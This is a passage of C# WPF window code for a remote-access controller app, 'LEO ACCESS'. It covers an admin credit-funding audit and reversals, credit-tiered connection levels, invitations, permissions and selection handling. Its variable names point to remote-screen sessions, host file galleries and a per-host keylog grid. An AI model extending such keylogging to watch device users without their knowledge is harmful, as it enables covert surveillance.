        if (!_adminVm.IsAdmin)
            return;
        AdminFundingAuditStatusText.Text = "Loading funding history...";
        try
        {
            await _adminVm.LoadAdminFundingAuditAsync();
            ApplyAdminFundingAuditFilter();
            AdminFundingAuditStatusText.Text = _adminVm.AdminFundingAuditRows.Count == 0
                ? "No administrator funding operations have been recorded yet."
                : $"{_adminVm.AdminFundingAuditRows.Count} funding operation(s) loaded from persistent transaction records.";
            AdminFundingAuditGrid.SelectedItem = null;
            QueryFundingButton.IsEnabled = false;
        }
        catch (Exception ex)
        {
            AdminFundingAuditStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
    }

    private void RefreshFundingAuditButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(LoadAdminFundingAuditAsync, "RefreshFundingAudit");

    private void FundingAuditFilter_Changed(object sender, RoutedEventArgs e)
        => ApplyAdminFundingAuditFilter();

    private void FundingAuditFilter_Changed(object sender, SelectionChangedEventArgs e)
        => ApplyAdminFundingAuditFilter();

    private void ApplyAdminFundingAuditFilter()
    {
        if (AdminFundingAuditGrid is null)
            return;
        IEnumerable<AdminFundingAuditDto> query = _adminVm.AdminFundingAuditRows;
        var status = (FundingAuditStatusFilterCombo?.SelectedItem as ComboBoxItem)?.Content as string;
        query = status switch
        {
            "Completed" => query.Where(r => !r.IsReversed),
            "Reversed" => query.Where(r => r.IsReversed),
            _ => query
        };

        var term = FundingAuditSearchBox?.Text.Trim();
        if (!string.IsNullOrWhiteSpace(term))
        {
            query = query.Where(r =>
                r.ReferenceDisplay.Contains(term, StringComparison.OrdinalIgnoreCase)
                || r.RecipientDisplay.Contains(term, StringComparison.OrdinalIgnoreCase)
                || r.EmailDisplay.Contains(term, StringComparison.OrdinalIgnoreCase)
                || r.AdminDisplay.Contains(term, StringComparison.OrdinalIgnoreCase)
                || r.AmountDisplay.Contains(term, StringComparison.OrdinalIgnoreCase)
                || r.DateDisplay.Contains(term, StringComparison.OrdinalIgnoreCase)
                || r.TimeDisplay.Contains(term, StringComparison.OrdinalIgnoreCase)
                || r.StatusDisplay.Contains(term, StringComparison.OrdinalIgnoreCase));
        }

        AdminFundingAuditGrid.ItemsSource = query.ToList();
    }

    private void CopyAdminFundingAuditButton_Click(object sender, RoutedEventArgs e)
    {
        if (AdminFundingAuditGrid is null)
            return;
        var selected = AdminFundingAuditGrid.SelectedItems.OfType<AdminFundingAuditDto>().ToList();
        var rows = (selected.Count > 0
                ? selected
                : AdminFundingAuditGrid.Items.OfType<AdminFundingAuditDto>())
            .ToList();
        if (rows.Count == 0)
        {
            SetActivityStatus("No funding transactions to copy.");
            return;
        }

        string[] headers =
            ["Recipient", "Admin", "Amount", "Reference", "Date", "Time", "Status"];
        var text = PlainTextTableFormatter.Format(
            headers,
            rows.Select(row => (IReadOnlyList<string>)
            [
                row.RecipientDisplay,
                row.AdminDisplay,
                row.AmountDisplay,
                row.ReferenceDisplay,
                row.DateDisplay,
                row.TimeDisplay,
                row.StatusDisplay
            ]));

        _clipboardService.SetText(text);
        SetActivityStatus($"Copied {rows.Count} administrator funding transaction(s) with aligned columns.");
    }

    private void AccountCreditQuery_Click(object sender, System.Windows.Input.MouseButtonEventArgs e)
    {
        if (sender is not TextBlock { Tag: HostCreditTransactionDto row })
            return;
        var detail =
            $"Host: {row.HostDisplay}\n" +
            $"Amount: {row.AmountDisplay}\n" +
            $"Balance after: {row.BalanceDisplay}\n" +
            $"Reference: {row.ReferenceDisplay}\n" +
            $"Admin: {row.AdminDisplay}\n" +
            $"Date: {DisplayTime.Format(row.CreatedAt)}";
        new LeoAccess.Controller.Dialogs.LeonQueryPopupWindow(detail) { Owner = this }.ShowDialog();
        e.Handled = true;
    }

    private void AccountLeonHistoryButton_Click(object sender, RoutedEventArgs e)
    {
        if (UsersList.SelectedItem is not UserDto account)
            return;
        var window = new FundingHistoryWindow(
            _adminVm.SelectedAccountCreditHistory,
            account.HostCreditBalance)
        {
            Owner = this
        };
        ThemeManager.ApplyTheme(_currentTheme, window.Resources);
        window.ShowDialog();
    }

    private void AdminFundingAuditGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        QueryFundingButton.IsEnabled = _adminVm.IsPrimaryAdministrator
            && AdminFundingAuditGrid.SelectedItems.Count == 1
            && AdminFundingAuditGrid.SelectedItem is AdminFundingAuditDto { IsReversed: false };
    }

    private void QueryFundingButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => QueryFundingButton_ClickCoreAsync(sender, e), "QueryFundingButton_Click");

    private async Task QueryFundingButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (!_adminVm.IsPrimaryAdministrator)
        {
            SetActivityStatus("Query is available to the Primary Administrator only.");
            return;
        }

        if (AdminFundingAuditGrid.SelectedItem is not AdminFundingAuditDto funding)
        {
            SetActivityStatus("Select a funding transaction to query.");
            return;
        }

        if (funding.IsReversed)
        {
            SetActivityStatus("This funding transaction has already been reversed.");
            return;
        }

        if (!_confirmationService.Confirm(
                "Query Funding Transaction",
                $"Query and reverse {funding.Amount} Leon credited to '{funding.RecipientDisplay}'?\n\nThe amount will be deducted from the recipient balance. The balance may become negative. The original funding record remains and an auditable reversal record will be created.",
                isDestructive: true))
            return;

        try
        {
            QueryFundingButton.IsEnabled = false;
            var reversal = await _adminVm.ReverseFundingAsync(funding.Id);
            AdminFundingAuditStatusText.Text = $"Reversal completed: {reversal.Delta} Leon for {funding.RecipientDisplay}. Original record retained.";
            SetActivityStatus($"Funding transaction reversed for {funding.RecipientDisplay}.");
        }
        catch (Exception ex)
        {
            AdminFundingAuditStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            QueryFundingButton.IsEnabled = true;
        }
    }

    private void SyncChromeFromViewModel()
    {
        var isAdmin = _adminVm.IsAdmin;
        var isPrimary = isAdmin && _sessionClient.SignedInIsPrimaryAdministrator;
        var canInvite = _adminVm.CanManageInvitations;
        var isSignedIn = _adminVm.IsSignedIn;
        SyncFileEncryptionUi();

        var selfUser = _sessionClient.SignedInUserId is Guid selfId
            ? _adminVm.AllUsers.FirstOrDefault(u => u.Id == selfId)
            : null;
        _invitePermissionBaseCeiling = selfUser is null
            ? DevicePermissionBundles.All
            : UserPermissionPolicy.Effective(selfUser.PermissionCeiling, selfUser.PermissionSelection);
        _invitePermissionCeiling = _invitePermissionBaseCeiling;
        ApplyInvitePermissionCeiling(_invitePermissionBaseCeiling);

        var galleryAccountChanged = _galleryService.SetAccount(
            isSignedIn ? _sessionClient.SignedInAccountId : null,
            isAdmin);
        if (galleryAccountChanged)
        {
            _galleryHostFilter = null;
            _galleryHostFilterId = null;
            _keylogHostFilter = null;
            _keylogHostFilterId = null;
            GalleryItemsList.ItemsSource = null;
            _allKeylogRows = new List<LoginActivityRow>();
            KeylogGrid.ItemsSource = null;
            if (FilesView?.Visibility == Visibility.Visible && GallerySectionPanel?.Visibility == Visibility.Visible)
                RefreshGallery();
        }

        SyncRemoteScreenHostSelection();

        AuthShellGrid.Visibility = isSignedIn ? Visibility.Collapsed : Visibility.Visible;
        AuthenticatedShellGrid.Visibility = isSignedIn ? Visibility.Visible : Visibility.Collapsed;
        if (!isSignedIn)
        {
            _navigationHistory.Clear();
            _startupUpdateCheckDone = false;
            _updatePollTimer?.Stop();
            _recordedUpdateNotificationVersions.Clear();
            HideApplicationUpdateBanner();
        }
        if (isSignedIn && _pendingDeepLinkTarget is not null)
            Dispatcher.BeginInvoke(ApplyPendingDeepLinkTarget, System.Windows.Threading.DispatcherPriority.Background);
        if (isSignedIn && !_startupUpdateCheckDone)
        {
            _startupUpdateCheckDone = true;
            StartPeriodicUpdateChecks();
            _ = CheckForUpdatesOnStartupAsync();
        }

        Title = "LEO ACCESS";

        SidebarSectionLabel.Text = isAdmin ? "ADMINISTRATION" : "WORKSPACE";
        NavOverviewLabel.Text = "Overview";
        NavDevicesLabel.Text = "Host Devices";
        NavHelpLabel.Text = isAdmin ? "Diagnostics" : "Help & Support";
        OverviewTitleText.Text = "Overview";
        OverviewSubtitleText.Text = "View your online hosts, approve new requests and connect with one click.";
        HomeHelpButton.Content = isAdmin ? "Diagnostics" : "Help & Support";

        NavSignOutButton.Visibility = isSignedIn ? Visibility.Visible : Visibility.Collapsed;
        NavSignOutButton.IsEnabled = isSignedIn;
        ServerSettingsSection.Visibility = isPrimary && _serverSettingsPageOpen ? Visibility.Visible : Visibility.Collapsed;
        ServerMigrationSection.Visibility = isPrimary && _serverMigrationPageOpen ? Visibility.Visible : Visibility.Collapsed;
        SettingsHomePanel.Visibility = !isPrimary || (!_serverSettingsPageOpen && !_serverMigrationPageOpen)
            ? Visibility.Visible
            : Visibility.Collapsed;
        ServerNetworkCard.Visibility = isPrimary ? Visibility.Visible : Visibility.Collapsed;
        var settingsSubpageOpen = _serverSettingsPageOpen || _serverMigrationPageOpen;
        AdminDiagnosticsCard.Visibility = isAdmin && !settingsSubpageOpen ? Visibility.Visible : Visibility.Collapsed;
        EmailConfigurationCard.Visibility = isAdmin && !settingsSubpageOpen ? Visibility.Visible : Visibility.Collapsed;
        AdministratorContactCard.Visibility = isAdmin && _sessionClient.SignedInIsPrimaryAdministrator
            ? Visibility.Visible
            : Visibility.Collapsed;
        if (AdministratorContactCard.Visibility == Visibility.Visible
            && string.IsNullOrWhiteSpace(AdministratorContactEmailBox.Text))
        {
            _ = LoadAdministratorContactAsync();
        }
        OverviewActivationKeyCard.Visibility = isAdmin ? Visibility.Visible : Visibility.Collapsed;
        NavInvitationsButton.Visibility = canInvite ? Visibility.Visible : Visibility.Collapsed;
        NavUsersButton.Visibility = isAdmin ? Visibility.Visible : Visibility.Collapsed;
        NavHelpButton.Visibility = isAdmin ? Visibility.Collapsed : Visibility.Visible;
        AdminFundingAuditCard.Visibility = isAdmin ? Visibility.Visible : Visibility.Collapsed;
        QueryFundingPanel.Visibility = isAdmin && _adminVm.IsPrimaryAdministrator
            ? Visibility.Visible
            : Visibility.Collapsed;
        FundingAuditDescriptionText.Text = _adminVm.IsPrimaryAdministrator
            ? "All administrator funding transactions, including the administrator and recipient account."
            : "Funding transactions performed by the administrator account.";
        ServerSettingsTile.Visibility = isPrimary ? Visibility.Visible : Visibility.Collapsed;
        ServerMigrationSection.Visibility = isPrimary ? ServerMigrationSection.Visibility : Visibility.Collapsed;
        if (!isPrimary)
            HeaderStorageWarningBorder.Visibility = Visibility.Collapsed;
        if (isAdmin && _adminVm.ServerMigrationStatus is { } mig)
        {
            MigrationCurrentStatusText.Text =
                $"Active Endpoint : {mig.CurrentBackendBaseUrl}\n" +
                $"Status          : {mig.MigrationStatus} (Config Version v{mig.ConfigVersion})\n" +
                $"Replacement URL : {mig.ReplacementBackendBaseUrl ?? "(none staged)"}\n" +
                $"Previous URL    : {mig.PreviousBackendBaseUrl ?? "(none)"}";
        }

        // Controller Host-Credit Wallet visibility & zero-credit banner (Prompt 3)
        var showControllerCredits = isSignedIn && !isAdmin;
        HostCreditBadgeBorder.Visibility = showControllerCredits ? Visibility.Visible : Visibility.Collapsed;
        HostCreditBadgeText.Text = _adminVm.HostCreditBalanceSummary;
        ControllerCreditWalletCard.Visibility = showControllerCredits ? Visibility.Visible : Visibility.Collapsed;
        ControllerWalletAmountText.Text = $"\u264C {_adminVm.HostCreditBalance}";
        ControllerWalletHintText.Text = string.Empty;
        var unread = _adminVm.UnreadNotificationCount;
        NotificationBadgeBorder.Visibility = unread > 0 ? Visibility.Visible : Visibility.Collapsed;
        NotificationBadgeText.Text = unread > 99 ? "99+" : unread.ToString();
        var inviteBalance = _adminVm.HostCreditBalance;
        var inviteTier = _adminVm.IsAdmin
            ? ConnectionAccessLevel.FullAccess
            : ConnectionAccessPolicy.AffordableLevel(inviteBalance);
        InviteZeroCreditBanner.Visibility = !isAdmin && inviteTier != ConnectionAccessLevel.FullAccess
            ? Visibility.Visible
            : Visibility.Collapsed;
        InviteZeroCreditBannerText.Text = inviteTier switch
        {
            ConnectionAccessLevel.None =>
                "Low balance. A minimum of 5 Leon is required to connect, please Top Up.",
            ConnectionAccessLevel.ViewOnly =>
                "View Only (5 Leon). Standard Control requires 10 Leon and Full Access requires 15 Leon.",
            ConnectionAccessLevel.StandardControl =>
                "Standard Control (10 Leon). Full Access requires 15 Leon.",
            _ => string.Empty
        };
        GenerateInvitationButton.IsEnabled = canInvite;
        if (InviteAutoApproveCheck is not null)
        {
            InviteAutoApproveCheck.IsEnabled = canInvite;
        }

        if (_adminVm.StatusBannerSequence != _lastDisplayedStatusBannerSequence)
        {
            _lastDisplayedStatusBannerSequence = _adminVm.StatusBannerSequence;
            SetActivityStatus(_adminVm.StatusBannerText);
        }

        GlobalLoadingBar.Visibility = _adminVm.IsLoading ? Visibility.Visible : Visibility.Collapsed;
        if (_adminVm.HasError)
            ShowTemporaryGlobalError(_adminVm.ErrorMessage);
        else
            ShowTemporaryGlobalError(null);

        RefreshHostIdentityState();
        KpiTotalDevicesText.Text = _adminVm.SavedHostsCount.ToString();
        KpiOnlineDevicesText.Text = _adminVm.OnlineDevicesCount.ToString();
        KpiOfflineDevicesText.Text = _adminVm.OfflineDevicesCount.ToString();
        KpiPendingDevicesText.Text = _adminVm.PendingDevicesCount.ToString();
        KpiActiveSessionsText.Text = _adminVm.ActiveConnectionsCount.ToString();
        KpiActiveInvitationsText.Text = _adminVm.ActiveInvitationsCount.ToString();
        UpdateActiveSessionIndicator();

        var liveStatus = _adminVm.LiveStatusSnapshot;
        if (liveStatus.ShowOverviewBanner)
        {
            OverviewDisconnectedCard.Visibility = Visibility.Visible;
            OverviewStatusTitleText.Text = liveStatus.OverviewBannerTitle;
            OverviewHealthSummaryText.Text = liveStatus.OverviewBannerMessage;
            OverviewDisconnectedCard.Background = liveStatus.State == LiveConnectionState.AccessRevoked
                ? new SolidColorBrush((Color)ColorConverter.ConvertFromString("#FEF2F2"))
                : (Brush)FindResource("WarningBgBrush");
            OverviewDisconnectedCard.BorderBrush = liveStatus.State == LiveConnectionState.AccessRevoked
                ? new SolidColorBrush((Color)ColorConverter.ConvertFromString("#FECACA"))
                : (Brush)FindResource("WarningBorderBrush");
        }
        else
        {
            OverviewDisconnectedCard.Visibility = Visibility.Collapsed;
            OverviewStatusTitleText.Text = string.Empty;
            OverviewHealthSummaryText.Text = string.Empty;
        }

        DevicesEmptyText.Text = _adminVm.DevicesEmptyMessage;


        HubBadgeText.Text = liveStatus.Label;
        HubBadgeBorder.ToolTip = liveStatus.Detail;
        HubBadgeBorder.Background = new SolidColorBrush((Color)ColorConverter.ConvertFromString(liveStatus.BadgeBackgroundHex));
        HubBadgeBorder.BorderBrush = new SolidColorBrush((Color)ColorConverter.ConvertFromString(liveStatus.BadgeBorderHex));
        HubBadgeText.Foreground = new SolidColorBrush((Color)ColorConverter.ConvertFromString(liveStatus.BadgeForegroundHex));

        RefreshFilesHostDropdown();

        AccountSecurityStatusText.Text = !isSignedIn
            ? "Not signed in. Enter your email address and password to continue."
            : $"Signed in as {AccountIdentity.DisplayEmail(_sessionClient.SignedInEmail)} ({_sessionClient.SignedInRole}).";
        NavSignOutButton.IsEnabled = isSignedIn;

        // A row selected in either invitation grid owns the preview. Do not let a
        // background ViewModel refresh replace it with the latest-created invitation
        // while the async selection payload is still loading.
        if (InvitationLinksGrid?.SelectedItem is InvitationViewItem selectedLink)
        {
            _selectedInvitationId = selectedLink.Id;
            _selectedInvitationLinkKey = selectedLink.Id.ToString("N");
            _selectedInvitationIsConnection = false;
            ApplyInvitationLinkSummary(selectedLink);
        }
        var invitationRowSelected = InvitationLinksGrid?.SelectedItem is not null
            || OverviewInvitationsList?.SelectedItem is not null;
        if (_selectedInvitationId is null && !invitationRowSelected && !_suppressInvitationLinkFill)
        {
            GeneratedInviteLinkBox.Text = _adminVm.LatestInvitationLink;
            GeneratedInviteMetaText.Text = _adminVm.LatestInvitationExpiresAt is DateTimeOffset exp
                ? $"Invitation: {_adminVm.LatestInvitationMaskedPreview} | Expires: {DisplayTime.Format(exp)}"
                : string.Empty;
        }

        RestoreSelections();
        UpdateAllInvitationSelectionIndicators();
    }

    /// <summary>
    /// Rebuilds the canonical Host map from the server device list plus the local Gallery and
    /// Keylogs identities, then folds unprotected files from retired device ids into the
    /// canonical Host folder. Runs on every device refresh and is idempotent.
    /// </summary>
    private void RefreshHostIdentityState()
    {
        try
        {
            var localIdentities = _galleryService.ListHostIdentities().ToList();
            localIdentities.AddRange(_allKeylogRows.Select(row =>
                new HostStorageIdentity(
                    row.HostDeviceId,
                    row.DisplayHost,
                    row.At)));

            _hostIdentities.Refresh(_adminVm.AllDevices, localIdentities);
            if (string.IsNullOrWhiteSpace(_galleryService.AccountCode)
                || _adminVm.AllDevices.Count == 0)
            {
                return;
            }

            foreach (var canonical in _hostIdentities.Identities)
            {
                if (canonical.HostId == Guid.Empty)
                    continue;

                foreach (var aliasId in _hostIdentities.GetAliasIds(canonical.HostId))
                {
                    if (aliasId == Guid.Empty || aliasId == canonical.HostId)
                        continue;

                    var pairKey = aliasId.ToString("N") + "->" + canonical.HostId.ToString("N");
                    if (_mergedHostPairs.Contains(pairKey))
                        continue;

                    var alias = _hostIdentities.Resolve(aliasId, null);
                    if (_galleryService.MergeHostStorage(
                            aliasId, alias.HostName, canonical.HostId, canonical.HostName) > 0)
                    {
                        _mergedHostPairs.Add(pairKey);
                    }
                }
            }
        }
        catch (Exception ex)
        {
            SetActivityStatus($"Host identity merge skipped: {ex.Message}");
        }
    }

    private static bool RestoreSelectorSelection<T>(
        System.Windows.Controls.Primitives.Selector selector,
        IEnumerable<T> items,
        Func<T, string> keySelector,
        string? key,
        int fallbackIndex = -1)
    {
        if (selector is null || key is null)
            return false;

        var list = items?.ToList() ?? [];
        var match = list.FirstOrDefault(item =>
            string.Equals(keySelector(item), key, StringComparison.OrdinalIgnoreCase));
        if (match is not null)
        {
            selector.SelectedItem = match;
            return true;
        }

        // The previous row no longer exists after a refresh/delete. Clear selection
        // instead of silently jumping to an unrelated neighbour by index.
        selector.SelectedItem = null;
        return false;
    }

    private void MainWindow_PreviewMouseLeftButtonDown(object sender, MouseButtonEventArgs e)
    {
        if (e.OriginalSource is not DependencyObject source)
            return;

        if (FindVisualParent<System.Windows.Controls.Primitives.ScrollBar>(source) is not null
            || FindVisualParent<System.Windows.Controls.Primitives.TextBoxBase>(source) is not null
            || FindVisualParent<ComboBox>(source) is not null
            || FindVisualParent<ComboBoxItem>(source) is not null
            || FindVisualParent<System.Windows.Controls.Primitives.Popup>(source) is not null)
        {
            return;
        }

        var clickedHeader = FindVisualParent<System.Windows.Controls.Primitives.DataGridColumnHeader>(source);
        var clickedGrid = FindVisualParent<DataGrid>(source);
        var clickedList = FindVisualParent<ListBox>(source);
        var rowCheckBox = FindVisualParent<RowSelectionCheckBox>(source);
        if (FindVisualParent<CheckBox>(source) is not null && rowCheckBox is null)
            return;

        if (clickedGrid is not null)
        {
            _activeSelectionGrid = clickedGrid;
            _activeSelectionList = null;
        }
        else if (clickedList is not null)
        {
            _activeSelectionList = clickedList;
            _activeSelectionGrid = null;
        }

        if (rowCheckBox is not null && clickedGrid is not null)
        {
            if (!ConfirmDiscardPermissionEdits(
                    checkHost: ReferenceEquals(clickedGrid, DevicesList),
                    checkAccount: ReferenceEquals(clickedGrid, UsersList)))
            {
                return;
            }

            // The checkbox owns the row toggle, but the clicked grid must also become
            // the active grid so Ctrl+A/Delete/Esc target it and other grids clear.
            ClearSelectionsExcept(clickedGrid, null);
            return;
        }

        if (clickedHeader is not null)
        {
            // Headers are intentionally stiff: no sort, resize, selection, or preview
            // change. Return before the ButtonBase branch so the header never swallows
            // or clears an unrelated selection.
            return;
        }

        if (Keyboard.Modifiers.HasFlag(ModifierKeys.Control)
            && clickedGrid?.SelectionMode == DataGridSelectionMode.Single
            && FindVisualParent<DataGridRow>(source) is { IsSelected: true })
        {
            if (!ConfirmDiscardPermissionEdits(
                    checkHost: ReferenceEquals(clickedGrid, DevicesList),
                    checkAccount: ReferenceEquals(clickedGrid, UsersList)))
            {
                return;
            }

            // CenteredDataGrid clears the row; drop its restore key first so the
            // SelectionChanged handler cannot immediately re-select it.
            ClearSingleSelectionState(clickedGrid);
            return;
        }

        if (FindVisualParent<System.Windows.Controls.Primitives.ButtonBase>(source) is not null)
            return;

        if (clickedGrid is null && clickedList is null && IsInsideProtectedDetailPanel(source))
            return;

        // Child master/detail surfaces keep the parent row highlighted (inactive
        // focus) and clear only themselves when their empty space is clicked.
        if (ReferenceEquals(clickedGrid, SelectedUserHostsList))
        {
            if (FindVisualParent<DataGridRow>(source) is null)
                clickedGrid.UnselectAll();
            return;
        }

        // Picking a variable must keep the template being edited highlighted.
        if (ReferenceEquals(clickedList, EmailTemplateVariablesList))
        {
            ClearSelectionsExcept(null, clickedList, EmailTemplatesList);
            return;
        }

        if (clickedGrid is not null)
        {
            // Clicking a row keeps that list highlighted; clicking empty grid space is an
            // unrelated surface and clears every highlight, including this list.
            if (FindVisualParent<DataGridRow>(source) is null)
                ClearSelectionsExcept(null, null);
            else
                ClearSelectionsExcept(clickedGrid, null);
            return;
        }
        if (clickedList is not null)
        {
            if (FindVisualParent<ListBoxItem>(source) is null)
                ClearSelectionsExcept(null, null);
            else
                ClearSelectionsExcept(null, clickedList);
            return;
        }

        // Clicking any non-control surface (including inside the same section tile)
        // clears list selections. Buttons and inputs retain the selection they act on.
        ClearSelectionsExcept(null, null);
    }

    private void MainWindow_PreviewTouchDown(object sender, TouchEventArgs e)
    {
        if (e.OriginalSource is not DependencyObject source)
            return;
        if (FindVisualParent<System.Windows.Controls.Primitives.ScrollBar>(source) is not null
            || FindVisualParent<System.Windows.Controls.Primitives.TextBoxBase>(source) is not null
            || FindVisualParent<ComboBox>(source) is not null
            || FindVisualParent<ComboBoxItem>(source) is not null
            || FindVisualParent<System.Windows.Controls.Primitives.Popup>(source) is not null
            || FindVisualParent<CheckBox>(source) is not null)
        {
            return;
        }

        var header = FindVisualParent<System.Windows.Controls.Primitives.DataGridColumnHeader>(source);
        var clickedGrid = FindVisualParent<DataGrid>(source);
        var clickedList = FindVisualParent<ListBox>(source);
        if (header is not null)
            return;
        if (FindVisualParent<System.Windows.Controls.Primitives.ButtonBase>(source) is not null)
            return;
        if (clickedGrid is null && clickedList is null && IsInsideProtectedDetailPanel(source))
            return;

        if (ReferenceEquals(clickedGrid, SelectedUserHostsList))
        {
            if (FindVisualParent<DataGridRow>(source) is null)
                clickedGrid.UnselectAll();
            return;
        }
        if (ReferenceEquals(clickedList, EmailTemplateVariablesList))
        {
            ClearSelectionsExcept(null, clickedList, EmailTemplatesList);
            return;
        }

        // Touch screens commonly promote a tap to a mouse event only after the touch
        // has already begun; clear immediately so a tap can never leave a stale highlight.
        if (clickedGrid is not null && FindVisualParent<DataGridRow>(source) is not null)
        {
            ClearSelectionsExcept(clickedGrid, null);
            return;
        }
        if (clickedList is not null && FindVisualParent<ListBoxItem>(source) is not null)
        {
            ClearSelectionsExcept(null, clickedList);
            return;
        }
        ClearSelectionsExcept(null, null);
    }

    private void MainWindow_PreviewKeyDown(object sender, KeyEventArgs e)
    {
        if (e.Key == Key.Escape)
        {
            if (NotificationPopup?.IsOpen == true)
            {
                NotificationPopup.IsOpen = false;
                e.Handled = true;
                return;
            }
            if (NotificationDetailPopup?.IsOpen == true)
            {
                NotificationDetailPopup.IsOpen = false;
                e.Handled = true;
                return;
            }
            if (IsTextInputFocused() || RemoteVideoSurface?.IsKeyboardFocusWithin == true)
                return;

            ClearSelectionsExcept(null, null);
            e.Handled = true;
            return;
        }

        if (IsTextInputFocused() || RemoteVideoSurface?.IsKeyboardFocusWithin == true)
            return;

        var focused = Keyboard.FocusedElement as DependencyObject;
        var grid = FindVisualParent<DataGrid>(focused) ?? _activeSelectionGrid;
        if (grid is not null)
        {
            _activeSelectionGrid = grid;
            _activeSelectionList = null;
        }

        if (Keyboard.Modifiers.HasFlag(ModifierKeys.Control) && e.Key == Key.A && grid is not null)
        {
            if (grid.SelectionMode == DataGridSelectionMode.Extended)
            {
                grid.SelectAll();
                e.Handled = true;
            }
            return;
        }

        if (e.Key == Key.Enter && grid is not null)
        {
            if (ReferenceEquals(grid, DevicesList) && grid.SelectedItem is DeviceDto device)
            {
                OpenPermissionsForDevice(device.Id);
                e.Handled = true;
            }
            else if (ReferenceEquals(grid, GalleryItemsList) && grid.SelectedItem is GalleryItem item)
            {
                try
                {
                    var path = _galleryService.PrepareForOpen(item);
                    System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(path) { UseShellExecute = true });
                }
                catch (Exception ex)
                {
                    GalleryStatusText.Text = $"Could not open '{item.FileName}': {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}";
                }
                e.Handled = true;
            }
            else if (ReferenceEquals(grid, OverviewOnlineDevicesList) && grid.SelectedItems.Count == 1)
            {
                OverviewConnectButton_Click(OverviewConnectButton, new RoutedEventArgs());
                e.Handled = true;
            }
            return;
        }

        if (e.Key == Key.Delete && grid is not null)
        {
            if (ReferenceEquals(grid, GalleryItemsList))
                GalleryDeleteButton_Click(this, new RoutedEventArgs());
            else if (ReferenceEquals(grid, KeylogGrid))
                DeleteLoginEventsButton_Click(this, new RoutedEventArgs());
            else if (ReferenceEquals(grid, OverviewInvitationsList))
                OverviewDeleteInviteButton_Click(this, new RoutedEventArgs());
            else if (ReferenceEquals(grid, InvitationLinksGrid))
                DeleteInvitationLinkButton_Click(this, new RoutedEventArgs());
            else
                return;
            e.Handled = true;
        }
    }

    private static bool IsTextInputFocused()
    {
        if (Keyboard.FocusedElement is not DependencyObject focused)
            return false;
        return focused is System.Windows.Controls.Primitives.TextBoxBase
            or System.Windows.Controls.PasswordBox
            or ComboBox
            || FindVisualParent<System.Windows.Controls.Primitives.TextBoxBase>(focused) is not null
            || FindVisualParent<System.Windows.Controls.PasswordBox>(focused) is not null
            || FindVisualParent<ComboBox>(focused) is not null;
    }

    private bool IsInsideProtectedDetailPanel(DependencyObject source) =>
        IsVisualWithin(source, HostDetailsPanel)
        || IsVisualWithin(source, AccountDetailsPanel)
        || IsVisualWithin(source, InvitationPreviewCard)
        || IsVisualWithin(source, InvitationCreateColumn);

    private static bool IsVisualWithin(DependencyObject source, DependencyObject? ancestor)
    {
        if (ancestor is null)
            return false;
        for (var current = source; current is not null; current = GetParentSafe(current))
        {
            if (ReferenceEquals(current, ancestor))
                return true;
        }
        return false;
    }

    private static DependencyObject? GetParentSafe(DependencyObject current)
    {
        if (current is Visual or System.Windows.Media.Media3D.Visual3D)
            return VisualTreeHelper.GetParent(current);
        return LogicalTreeHelper.GetParent(current)
            ?? (current is ContentElement content ? ContentOperations.GetParent(content) : null);
    }

    private void ClearSingleSelectionState(DataGrid grid)
    {
        if (ReferenceEquals(grid, UsersList))
        {
            _selectedUserId = null;
            _selectedUserIndex = -1;
            _userSelectionVersion++;
        }
        else if (ReferenceEquals(grid, DevicesList))
        {
            _selectedDeviceId = null;
            _selectedDeviceIndex = -1;
        }
    }

    private bool ConfirmDiscardPermissionEdits(bool checkHost = true, bool checkAccount = true)
    {
        if (checkHost
            && DevicesList?.SelectedItem is DeviceDto dirtyDevice
            && HostPermissionEditor.HasTarget
            && HostPermissionEditor.HasUnsavedChanges)
        {
            var discard = _confirmationService.Confirm(
                "Unsaved Permission Changes",
                $"Permission changes for '{dirtyDevice.DisplayName}' have not been saved.\n\n" +
                "Click OK to discard them, or Cancel to keep editing.",
                isDestructive: true);
            if (!discard)
                return false;
        }

        if (checkAccount
            && UsersList?.SelectedItem is UserDto dirtyUser
            && AccountPermissionEditor.HasTarget
            && AccountPermissionEditor.HasUnsavedChanges)
        {
            var discard = _confirmationService.Confirm(
                "Unsaved Permission Changes",
                $"Global permission changes for '{dirtyUser.UsernameDisplay}' have not been saved.\n\n" +
                "Click OK to discard them, or Cancel to keep editing.",
                isDestructive: true);
            if (!discard)
                return false;
        }

        return true;
    }

    private void ClearSelectionsExcept(DataGrid? keepGrid, ListBox? keepList, ListBox? keepList2 = null)
    {
        // Empty-space clicks used to bypass both permission editors' dirty guards.
        if (!ConfirmDiscardPermissionEdits(
                checkHost: !ReferenceEquals(keepGrid, DevicesList),
                checkAccount: !ReferenceEquals(keepGrid, UsersList)))
        {
            return;
        }

        var keepInvitationSelection = ReferenceEquals(keepGrid, InvitationLinksGrid)
            || ReferenceEquals(keepGrid, OverviewInvitationsList);
        var hadInvitationSelection = _selectedInvitationId is not null
            || _selectedInvitationKey is not null
            || _selectedInvitationLinkKey is not null
            || _selectedOverviewInvitationKey is not null;

        // Reset restore-state before clearing so selection-changed handlers do not
        // immediately re-select the row that the user just clicked away from.
        if (!ReferenceEquals(keepGrid, UsersList))
        {
            _selectedUserId = null;
            _selectedUserIndex = -1;
        }
        if (!ReferenceEquals(keepGrid, DevicesList))
        {
            _selectedDeviceId = null;
            _selectedDeviceIndex = -1;
        }
        if (!ReferenceEquals(keepGrid, InvitationLinksGrid)
            && !ReferenceEquals(keepGrid, OverviewInvitationsList))
        {
            _selectedInvitationKey = null;
            _selectedInvitationIndex = -1;
            _selectedInvitationId = null;
            _selectedInvitationIsConnection = false;
        }
        if (!ReferenceEquals(keepGrid, InvitationLinksGrid))
        {
            _selectedInvitationLinkKey = null;
            _selectedInvitationLinkIndex = -1;
        }
        if (!ReferenceEquals(keepGrid, OverviewInvitationsList))
        {
            _selectedOverviewInvitationKey = null;
            _selectedOverviewInvitationIndex = -1;
        }
        if (!ReferenceEquals(keepList, NotificationsList))
        {
            _selectedNotificationKey = null;
            _selectedNotificationIndex = -1;
        }

        foreach (var grid in new[]
                 {
                     DevicesList, OverviewPendingList, OverviewOnlineDevicesList,
                     OverviewInvitationsList, InvitationLinksGrid,
